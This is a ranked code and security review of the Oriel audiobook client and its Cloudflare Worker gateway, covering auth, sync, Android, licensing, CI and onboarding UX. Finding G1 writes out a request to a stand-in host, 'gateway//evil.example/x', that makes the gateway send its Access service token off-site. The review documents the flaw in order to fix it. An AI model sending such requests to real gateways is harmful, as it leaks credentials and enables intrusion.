# Oriel review, 2026-12-24

Reviewed: `~/code/oriel` at `746560b` (master) and `~/code/oriel-gateway` at `473a9ea`. Read-only. No build or test suite was run, nothing touched the network or the live gateway. Every finding below was checked against the code at the cited lines unless it says "unverified".

How findings were confirmed: by reading the code paths end to end. Finding G1 was also reproduced offline by calling `proxy()` from `src/proxy.js` in Node with a stubbed `fetch` and a stubbed D1 binding.

Not covered in depth: the ebook reader (`src/reader`, about 6,000 lines), the download manager internals, the iOS Objective-C++ sources, and most of the 4,200 lines of Android Java beyond the manifest, `TokenVault`, `CoverProvider`, `UiLauncher` and the session connect policy.

## 1. Ranked findings

Severity: high = fix before more devices are paired or before a release; med = fix before a public release; low = polish or hardening.

| ID | Sev | Area | File:line | Problem | Suggested fix |
|---|---|---|---|---|---|
| G1 | high | Gateway security | `oriel-gateway/src/proxy.js:66` (headers at 70-72) | Any approved device can make the Worker send the Cloudflare Access service token to a host of its choice. `new URL(url.pathname, origin)` treats a path that starts with `//` as scheme-relative, so `GET https://gateway//evil.example/x` is fetched from `https://evil.example/x` with `CF-Access-Client-Id` and `CF-Access-Client-Secret` attached. Reproduced offline with a stubbed `fetch`. The gateway exists so that no device ever holds this secret, and revoking the device afterwards does not take the secret back. Unverified: whether Cloudflare's edge collapses `//` before the Worker sees the URL (I believe it does not by default). | Build the target from the origin: `const target = new URL(origin); target.pathname = url.pathname;` then refuse unless `target.origin === origin.origin`. Add a test for `//host/`, `/\host/` and `/a/..//host/`. Rotate the service token if any device other than the owner's was ever approved. |
| S1 | high | Sync, multi-account | `src/app/oriel_core.cpp:289-294`, `:93-100`; `src/api/audio_sync.cpp:18` | Sign-out clears nothing but the token and the in-memory library. `audio-positions.json`, `ebook-positions.json`, `finished-marks.json`, `cross-format.json`, `catalog.json`, `browse.json` and the cover cache stay, and none is keyed by server or user. When another account signs in, `loginSucceeded` runs `syncAll()` and `syncFinishedMarks()`, which upload the previous user's queued positions, listening sessions and finished marks into the new account. The cached catalog (and the Android Auto tree) of the previous user is also shown until the first refresh lands. | Key every store by `user@server` (a subdirectory per account), or flush then delete them on sign-out. Never upload a queue entry recorded under another account. Add a test: queue offline, sign out, sign in as someone else, assert no PATCH. |
| C1 | high | Auth | `src/api/abs_client.cpp:207-213`; `src/api/session.cpp:192-197` | A failed token refresh signs the user out for good. On a 401 the client calls `/auth/refresh`; if that call fails for any reason (timeout, 5xx, gateway 429, network drop) the caller gets the original 401 with `authFailed = true`. During restore, `Session` then deletes the access token and the still-valid refresh token from the keychain and shows "Your session expired". | When the refresh fails without a 401/403 of its own, hand the caller a network-type failure (`authFailed = false`). Delete stored credentials only when the refresh itself was refused. |
| C2 | med | Concurrency | `src/app/oriel_core.cpp:63-66`; `src/app/main.cpp:279-303` | The single-writer lock does not hold. `QLockFile::setStaleLockTime(30000)` makes a lock older than 30 s count as stale even when its owner is alive (Qt's documentation says a long-held lock needs `setStaleLockTime(0)`), so a second `--core` process started later takes the lock and both write the queues. Separately, the normal desktop path uses `WriterMode::Always` with no lock and no single-instance check, so two Oriel windows write the same files. Qt behaviour stated from its documentation, not re-read in Qt's source. | `setStaleLockTime(0)` (the PID check still clears a crashed owner). Add a single-instance guard on desktop that raises the existing window. |
| G2 | med | Gateway DoS | `oriel-gateway/src/pair.js:89`, `:102`, `:124`; `src/devapi.js:9`; `src/admin.js:63` | Per-device rate limits are counted before the signature is checked. Anyone who knows a device id (it is in the pairing link and QR, which the docs call not secret) can use up `session:<id>` (30 per minute) and keep that device from ever getting a session, or block its poll, claim and management calls. | Verify the signature first, then count. Keep a separate per-IP limit for unsigned garbage. |
| G3 | med | Gateway DoS | `oriel-gateway/src/pair.js:54`, `:69-71`; handoff line 34 | `/pair/start` is unauthenticated, limited to 10 per IP per 10 minutes, with a global cap of 20 pending. Two addresses can hold the cap full so nobody can pair, and each request pushes a notification to the owner. The WAF rules that would bound this are written but not installed. | Install the WAF rules before cutover. Consider a per-IP pending cap (2 or 3) and coalescing notifications. |
| C3 | med | Auth | `src/api/session.cpp:192-197`; `src/api/abs_client.cpp:193` | Restore treats any 401 or 403 on `/api/me` as "Audiobookshelf rejected the token" and deletes it. A reverse proxy, Authelia, a WAF or a captive portal answering 401/403 has the same effect. Only Cloudflare Access and the Oriel gateway are told apart. | Sign out in memory but keep the stored token unless the answer is recognisably from Audiobookshelf (for example JSON from Express, or a second confirming request). |
| S2 | med | Security | `src/api/request_gate.cpp:95-102`, `:148-158` | "Same registered domain" is computed as the last two labels. For a server at `books.example.co.uk` the Access service token is allowed to go to every `*.co.uk` host; for `me.duckdns.org`, to every DuckDNS user. Exposure needs a request to such a host (a server-supplied URL or the BookBridge address), so it is not directly exploitable, but the rule is wrong and `docs/remote-access.md` describes it as safe. | Send the token to the exact server host and the configured BookBridge host only, or use a public-suffix list. |
| S3 | med | Security | `src/api/stream_proxy.cpp:52` | The loopback audio relay follows redirects with `NoLessSafeRedirectPolicy`. Every other request path uses the same-host guard in `safe_redirect.h`. A redirect from the media URL to another host is followed, and Qt copies the raw request headers (gateway session, Access token) to it. `docs/remote-access.md` says redirects stay on the host. | Use `prepareRedirects` / `guardRedirects` here too. |
| A1 | med | Android | `packaging/android/src/org/oriel/core/TokenVault.java:63-66` | `read()` deletes the vault entry on any exception, not only on a failed authentication tag or a permanently invalidated key. A transient Keystore error therefore signs the user out, and on a device using the software fallback key it destroys the gateway device key, which forces a new pairing. | Delete only on `AEADBadTagException`, `KeyPermanentlyInvalidatedException` and bad format. Otherwise return an error and keep the file. |
| L1 | med | Licensing | `THIRD-PARTY-NOTICES.md`; `packaging/android/build.gradle:11-14`; `.github/workflows/release.yml:35` | The notices do not mention anything the Android APK ships beyond Qt: AndroidX Core, Media3 (and its transitive Guava and Kotlin libraries) and the OpenSSL build are all Apache-2.0 and need the licence text and notices. `LICENSES/` has no Apache-2.0 text, and no BSD-2-Clause text for micro-ecc (rule 3 of `docs/licensing.md`). `docs/licensing.md` "What was checked" covers the Linux desktop build only. | Add rows and texts; generate the Android list from the Gradle dependency report. Add an APK section to `docs/licensing.md`. |
| U1 | med | Desktop UX | `qml/views/LibraryView.qml:581-591`; nothing in `qml/AppWindow.qml` reads `library.loading` or `library.error` | The desktop library has no loading state and no error state. During the first load, and after any failed load (offline, gateway refusal, "No book libraries on this server"), it shows "No books here. Books added to your server library will show up here." The phone handles all three (`qml/mobile/LibraryPage.qml:697-715`). | Port the phone's three-way empty state, with a Try again button. |
| U2 | med | Onboarding | `src/api/request_gate.cpp:12`; `src/api/abs_client.cpp:184-188`, `:264`; `qml/views/LoginView.qml:100`; `qml/mobile/LoginPage.qml:187` | Signing in at a gateway address before the device is paired answers "Remote access token rejected or missing". That is the legacy Cloudflare token wording; a gateway user has no token. The banner that has the right sentence ("This device is not connected to the Oriel gateway") is suppressed exactly when this error is shown. | Pick the message from the gateway phase in one place, and say what to do next: "This server is behind an Oriel gateway. Request access below, then sign in." |
| U3 | med | Onboarding | `qml/AppWindow.qml:452-455`; `src/api/session.cpp:150-169`; `src/api/gateway_manager.cpp:75` | Every desktop start shows the sign-in form (fields disabled, "Connecting...") while the keychain is read and `/api/me` answers; in gateway mode up to 4 s more, and up to the 20 s request timeout on a bad connection. Returning users see a login page they do not need. The phone has `session.ready` for this; the desktop does not. | Add a restoring state on desktop: show the cached library (it is already loaded from `catalog.json`) or a neutral splash until restore decides. |
| C4 | med | ABS protocol | `src/api/abs_client.cpp:598`, `:644-645` | Every install reports `deviceId: "oriel"` and `clientVersion: "0.1"` (the app is 0.2.0). All Oriel devices of a user look like one device to the server. Unverified server side: Audiobookshelf closes a user's open sessions for the same device when a new one starts, so two Oriel devices would close each other's sessions (the 404 reopen path hides it, at the cost of extra requests). | Persist a random per-install id, send the real version and a device name. |
| D1 | med | Docs | `README.md:5`, `:15-20`, `:54`, `:84-88`, `:92`; `docs/known-gaps.md:29`; `SECURITY.md:13`; `docs/remote-access.md:131` | The README describes a desktop-only project: "Mobile: Not available", "no signed builds", "Windows never built", "talks only to the server address you enter" (the gateway and BookBridge are also contacted), and "if you leave out the scheme, Oriel assumes https" (both sign-in forms reject that, see U4). `known-gaps.md` still lists licence texts as not wired into packages (they are, `packaging/linux/build-appimage.sh:42`, `packaging/macos/build-dmg.sh:51`). `SECURITY.md` names a `main` branch; the branch is `master`. `remote-access.md` says the app warns about plain http at sign-in; only the phone does. The handoff says `oriel-gateway` is not a git checkout; it is one, clean, at `473a9ea`. | One pass over README, known-gaps and SECURITY before the repo goes public. |
| B1 | med | CI/release | `.github/workflows/*.yml`; `.github/dependabot.yml` | Third-party actions are pinned by tag, not commit, in a workflow that receives the Android signing secrets. The release workflow builds and drafts a release without running the tests. Dependabot watches GitHub Actions only, not the Gradle dependencies (Media3, AndroidX). Windows is `continue-on-error` in both CI and release, so a broken Windows build is invisible. | Pin by SHA. Make `release` depend on a test job or on the CI result for the tagged commit. Add the `gradle` ecosystem for `packaging/android`. |
| A2 | low | Android | `packaging/android/AndroidManifest.xml:30-37` | No `android:allowBackup` or data-extraction rules, so the default applies: settings, the catalog, queues and vault ciphertext go into cloud backup and device transfer. The restored vault cannot be decrypted on the new device (handled as "key is gone"), but the library and listening data leave the device. | `android:allowBackup="false"`, or rules that exclude the vault, queues and catalog. |
| A3 | low | Android | `packaging/android/res/xml/network_security_config.xml:5` | Clear-text traffic is allowed for every host. The file's own comment says to revisit. | Allow clear text for the user's chosen http host only, or document the choice in the Play data-safety form. |
| U4 | low | Onboarding | `qml/views/LoginView.qml:23`; `qml/mobile/LoginPage.qml:44`; `src/api/session.cpp:9-10`; `README.md:85` | Both forms refuse an address without `http://` or `https://`, although `Session::normalizeUrl` adds `https://` and the README promises it. Typing `books.example.com` is the most likely first input. | Drop the QML check and let the C++ normalise; show the normalised address back in the field. |
| U5 | low | Onboarding | `qml/views/LoginView.qml` (no warning); `qml/mobile/LoginPage.qml:20`, `:141-160` | The plain-http warning exists on the phone only. | Share one component between both forms. |
| U6 | low | Onboarding | `packaging/android/src/org/oriel/UiLauncher.java:49-58`; `src/app/main.cpp:200` | The notification permission is requested at the first launch, before sign-in and with no explanation, and again whenever the core is restarted while the permission is missing. | Ask at the first Play or first download, after one line of explanation. |
| U7 | low | Onboarding | `qml/components/GatewayPanel.qml:127-170` | The pairing QR code cannot be used: nothing in the app or the admin page scans it (the admin page disables the camera by policy). The pairing link sits in a read-only text field with no Copy or Share button, which is awkward on a phone. | Remove the QR until a scanner exists, or add scanning to Devices. Add Copy and Share buttons. |
| U8 | low | Onboarding | `src/api/abs_client.cpp:198-203`, `:264`, `:284` | Sign-in never checks that the address is an Audiobookshelf server; `ping()` exists but only tests call it. A wrong address gives "Server returned HTTP 404" or "Unexpected response from server"; DNS failure, refused connection and no network all give "Cannot reach server". These strings are not translatable (`QStringLiteral`). | Ping first and say "No Audiobookshelf server answered at this address". Map `HostNotFoundError`, `ConnectionRefusedError` and offline to separate sentences. Wrap in `tr()`. |
| U9 | low | Copy | `qml/mobile/SettingsPage.qml:220`; `qml/views/SettingsView.qml:132-138` | The phone's sign-out sheet says "Your listening progress is already on the server" unconditionally; it is false when the offline queue is not empty (and see S1). The desktop dialog has a title and no body. | Check the queue: offer "Sync now, then sign out" when something is pending. Same text on both. |
| C5 | low | Robustness | `src/api/gateway_session.cpp:135`; `src/api/pairing_client.cpp:135` | `replayed_nonce` and `bad_nonce` retry immediately with no limit. A gateway that keeps answering that way produces a tight request loop. | Count these and fall back to the normal backoff after two. |
| G4 | low | Gateway | `oriel-gateway/src/proxy.js:59-62` | Each proxied request costs one D1 read, and a device is limited to 600 requests per minute per isolate. Scrolling a large library loads hundreds of covers; unverified whether real use reaches the limit (the app treats 429 as "not a refusal", so covers would just fail). | Cache the device status in the isolate for a few seconds; measure cover bursts on the phone. |
| S4 | low | Security | `src/api/request_gate.cpp:201` | Any response carrying a header that starts with `cf-access`, whatever its status, is treated as a gateway refusal. Unverified whether Cloudflare ever adds such a header to a successful response. | Require a 401/403 or a redirect as well. |
| P1 | low | Performance | `src/api/abs_client.cpp:334-340`; `src/app/oriel_core.cpp:607-611`, `:636` | The library is fetched whole and unminified (`limit=0&minified=0`) after a full `/api/me`. Each pull then scans the whole book list once per progress row. Fine for hundreds of books; several thousand will be slow on a phone. | Page the fetch or use the minified form; index books by id. |
| T1 | low | Tests | `tests/` | 86 fixed `QTest::qWait` / sleep calls (`tst_remote.cpp` 12, `tst_ui_page.cpp` 11, `tst_e2e.cpp` 7, `tst_manager.cpp` 7) and wall-clock assertions in `tst_perf.cpp` are flake candidates on shared runners. 28 `QSKIP`s. No test for: account switch with a non-empty queue (S1), a failed refresh (C1), the gateway path shapes in G1, a second writer after 30 s (C2). Four Windows tests fail unexplained (handoff). | Replace waits with `QTRY_*` / `QSignalSpy::wait`. Add the four missing cases. |
| R1 | low | Release | `CHANGELOG.md:7`, `:44` | `[0.2.0]` is dated 2026-12-20, yet builds from later commits are also 0.2.0 and their changes sit under `[Unreleased]`. A `v0.2.0` tag made now would publish notes that leave out mark-as-finished and the progress-bar guard. | Move the entries into 0.2.0 before tagging, or bump to 0.2.1. |
| M1 | low | Maintainability | `android/spike`, `android/a2-harness`, `android/a3-harness`; `RequestGate::withSessionQuery`; `GatewaySession::fetch(bool)`; `src/api/gateway_manager.cpp:72-74`; 16 MB of `mockups/` | Throwaway harnesses live in the main tree; `withSessionQuery` has tests but no caller; `fetch`'s parameter is unused; `restore()` leaves a permanent `changed` connection behind. No translation setup despite `qsTr` throughout. | Move harnesses to `tools/` or a branch; delete or use the rest. |

## 2. Onboarding flow

### What happens today

1. **First launch.** `main.cpp` builds the context and calls `session->restore()`. Desktop shows `LoginView`, phone shows `LoginPage`, because both are bound to `!loggedIn`. On Android the notification permission prompt appears first (U6).
2. **Server address.** One field with the placeholder `https://books.example.com`. No scheme is an error (U4). The phone warns about `http://`; the desktop does not (U5). Nothing checks the address until Sign In is pressed (U8). There is no discovery, no "recent servers", no paste-from-clipboard hint.
3. **Sign in.** User name and password only. No OpenID Connect, although Audiobookshelf supports it, and no API-key sign-in outside developer builds. Errors: "Wrong username or password" (also shown for any 403), "Cannot reach server", "Server returned HTTP n", "Request timed out", the certificate sentence. A keychain failure is reported and the session continues, which is good.
4. **Gateway pairing.** Hidden behind a collapsed row called "Remote access". A new user of a gateway-fronted server has no cue to open it; they press Sign In, get the token wording (U2), and the section opens by itself. Inside: explanation, address (prefilled from the server field), Request access, then code, fingerprint, countdown, QR, link, Cancel, and "First device? Claim with the owner's code". States waiting, denied, expired, revoked, offline and error each have a sentence. After approval the panel says "Connected through the gateway" and nothing tells the user to go back up and press Sign In. The pending request survives a restart with the same code, which is good.
5. **Library load.** Phone: "Loading your library / This takes a moment the first time", then content, or "Can't load your library" with Try again. Desktop: "No books here" for all three cases (U1). A server with only podcast libraries gives "No book libraries on this server" on the phone and an empty library on the desktop.
6. **First play.** `/play`, then the audio output. Failures surface as `player.error`. A book starts at the default speed, not the last used one (known gap).
7. **First sync.** Every 15 s while playing, and on pause, seek and quit. Failures fall into the offline queue. Nothing tells a new user that sync is working; desktop has "Sync now" with a result message.

### Dead ends and missing states

- Gateway address typed, Sign In pressed first: wrong message (U2).
- Approved through the gateway, then nothing happens until the user works out that Sign In is still needed.
- Denied or expired: a sentence and the Request access button return, but the reason a request was denied is never shown, and there is no way to contact the owner.
- Revoked while signed in: banner with "Open Settings". Good. Revoked while on the sign-in page: the same banner with "Show". Good.
- Offline at first launch with no saved session: "Cannot reach server" only after pressing Sign In; no offline hint.
- Offline with a saved session: signed in from cache after the failed check, which is right, but the desktop shows the sign-in form until then (U3).
- Desktop: library load failure is invisible (U1).
- Sign-out with a pending queue: no warning (U9), and the queue leaks into the next account (S1).

### Top 5 onboarding fixes

1. Give the gateway its own first-class step instead of a collapsed "Remote access" row, and fix the message (U2).
2. Desktop loading and error states for the library (U1).
3. No sign-in form flash for returning users (U3).
4. Accept an address without a scheme and check it is an Audiobookshelf server before asking for a password (U4, U8).
5. Continue automatically after gateway approval, and move the notification prompt to first play (U6).

### Proposed flow

**Step 1, address.** One field and a Continue button. Accept `books.example.com`, add `https://`, show the result. On Continue, call `/ping`:

- Audiobookshelf answers: go to step 3.
- The Oriel gateway answers (`X-Oriel-Gateway-Error: no_session`): go to step 2. No user has to know the word "gateway" in advance.
- Cloudflare Access login redirect: show the legacy token fields with one sentence of explanation.
- Nothing answers: separate sentences for "no such host", "connection refused", "certificate not trusted", "you are offline", each with Try again. For `http://` show the warning on both platforms.

**Step 2, device approval (only when step 1 found a gateway).** Title: "This server needs the owner's approval". Show the code large, the fingerprint, the countdown, and two buttons: Copy link and Share. Put "I am the owner: use a claim code" behind a link. When approved, go to step 3 without a tap. When denied or expired, say so and offer "Ask again". Keep the request across restarts as now.

**Step 3, sign in.** User name and password; show the server name from `/status` if available. Add "Sign in with OpenID" when the server advertises it. Keep the existing errors but split 401 ("Wrong username or password") from 403.

**Step 4, library.** Same three-way state on both platforms: loading, failed with Try again, empty with a reason ("This server has no audiobook libraries" when only podcasts exist). If a cached catalog exists, show it at once with a small "Updating" mark.

**Step 5, first play.** On Android, ask for notifications here: "Oriel shows playback controls in a notification". Then start.

**Returning users.** Never show step 1 to 3 while a stored session is being checked. Show the cached library; if the check ends in a real sign-out, slide the sign-in form in with "Your session expired".

**Sign out.** One sheet on both platforms. If the queue is empty: "Your progress is on the server. Downloads stay on this device." If not: "n positions have not been uploaded" with "Sync and sign out" and "Sign out anyway". Remove the account's queues and cache either way.

## 3. Project-wide notes

**Architecture.** The split is clean: `src/api` (network and sync), `src/audio`, `src/downloads`, `src/reader`, `src/app` (wiring), and one QML tree with desktop and phone shells. `RequestGate` as the single choke point for credentials is a good idea and the source-scanning test that forbids a bare `QNetworkAccessManager` backs it up. `OrielCore` is turning into a god object (680 lines of signal wiring that mixes sync policy, snapshot writing and media session setup); the finished-marks logic and the remote-progress logic would each be easier to test as their own class. `GatewayManager::json()` hands QML one JSON blob that three components each parse on every change, including once a second during the countdown; typed properties would be cheaper and safer.

**Sync.** The position queue, the three-rule resolver, the echo detection and the finished-mark guard with its grace period are careful work and well commented. The in-flight and resend bookkeeping for finished marks (`oriel_core.cpp:320-346`, `:402-414`) reads correctly, including the retry race fixed in `24252cd`. The weak points are outside the algorithms: stores are global rather than per account (S1), and the writer guarantee rests on a lock that expires (C2).

**Gateway.** Apart from G1 the design is sound: ES256 device keys, purpose-prefixed signed messages, nonce and timestamp checks, one-time hashed claim codes, a device row check on every proxied request, a request-header allow-list, an admin page built with `textContent` under a strict CSP, a CSRF check on Access-authenticated posts, and "last approver" protection done atomically in SQL. The wrong-code counter is read-then-write (`admin.js:79-81`), which lets concurrent guesses exceed five, but only an admin or an approver can guess and the space is 31^8, so it does not matter. The `?oriel_session=` form puts a 30 minute read credential into URLs; nothing uses it, so consider removing it until something does.

**Secrets on devices.** Desktop tokens go to the OS keychain, Android to an AES-GCM vault under a Keystore key with the account as associated data, the device key to the Keystore where possible. The gateway session lives in memory only. Log redaction is installed early in every process. Remaining exposure is the known `?token=` in cover and stream URLs.

**Android.** The two-process design (UI as a client of a `:core` service over a private local socket) is right for background playback. `PlaybackService` is exported, as it must be for Android Auto, and accepts every controller with all player commands (`LibraryCallback.java:163-168`); browsing is checked separately. That is normal for a media app and means any installed app can pause or seek. `RECEIVE_BOOT_COMPLETED` and `FOREGROUND_SERVICE_DATA_SYNC` will each need a justification in Play review. Android Auto, real car behaviour and the progress-bar guard on a touch screen remain untested by the project's own account.

**iOS and CarPlay.** Simulator only. Qt for iOS links statically, so the LGPL relink obligation needs object files or a commercial licence; `docs/licensing.md` states this openly and leaves it undecided. The CarPlay audio entitlement has to be requested from Apple before anything can be tested on a device.

**Accessibility.** Better than most Qt apps: about 570 `Accessible.*` uses, errors as text in a box rather than colour alone, the pairing code spelled out for screen readers. Gaps: `EmptyState.qml` has no accessible name, so the states in U1 are silent; the project itself lists "real screen reader" as never tried; the monospace labels ask for a family called "monospace", which is not a real family on every platform.

**Build and CI.** Linux x64/arm64, macOS and Android run; Windows is advisory. Versions come from one CMake line and the tag is checked against it, which is good. See B1 and R1.

**Docs.** There are many and most are accurate at the level of design. The public-facing three (README, known-gaps, SECURITY) lag the code by roughly two milestones (D1). `docs/name-candidates.md`, `docs/naming-checks.md`, `SPEC.md` and the mobile `a0`/`a2` results are history and could move to an archive folder.

## 4. Other ideas

Features an Audiobookshelf user will look for:

- OpenID Connect sign-in, and API-key sign-in in release builds.
- An opt-in for a self-signed certificate (trust on first use, with the fingerprint shown).
- More than one server or account, with a switcher. Fixing S1 by keying stores per account is the groundwork.
- Podcasts, collections and playlists, at least read-only.
- A play queue ("next in series" when a book ends).
- Listening statistics from `/api/me/listening-stats`.
- Per-book playback speed, skip silence and volume boost on Android (Media3 has all three).
- Automatic retry of failed downloads, a Wi-Fi-only switch, and a storage figure per book.
- Casting: two design documents exist and no code.

Polish:

- A device name field at pairing, so the owner's list says "Kitchen tablet" instead of a model number.
- Show the last successful sync time in Settings on both platforms.
- An in-app "Copy diagnostics" on desktop to match the phone's log share.

Distribution:

- Flathub and an AUR package for Linux, a Homebrew cask for macOS, notarisation now that a Developer ID exists, F-Droid for Android (the Gradle dependencies are AndroidX Core and Media3 only; whether F-Droid's build can reproduce the Qt and OpenSSL parts is unverified).
- Publish `SHA256SUMS.txt` signed, since the builds themselves are mostly unsigned.

Maintainability:

- Split `OrielCore`; replace `gatewayJson` with properties.
- A `tests/README` that says which tests are opt-in (live server, live gateway) and how to run them.
- The local `oriel-gateway` folder is a clean git checkout, so the handoff note about uncommitted changes can go. Add a regression test for G1 to its `test/unit.mjs`.
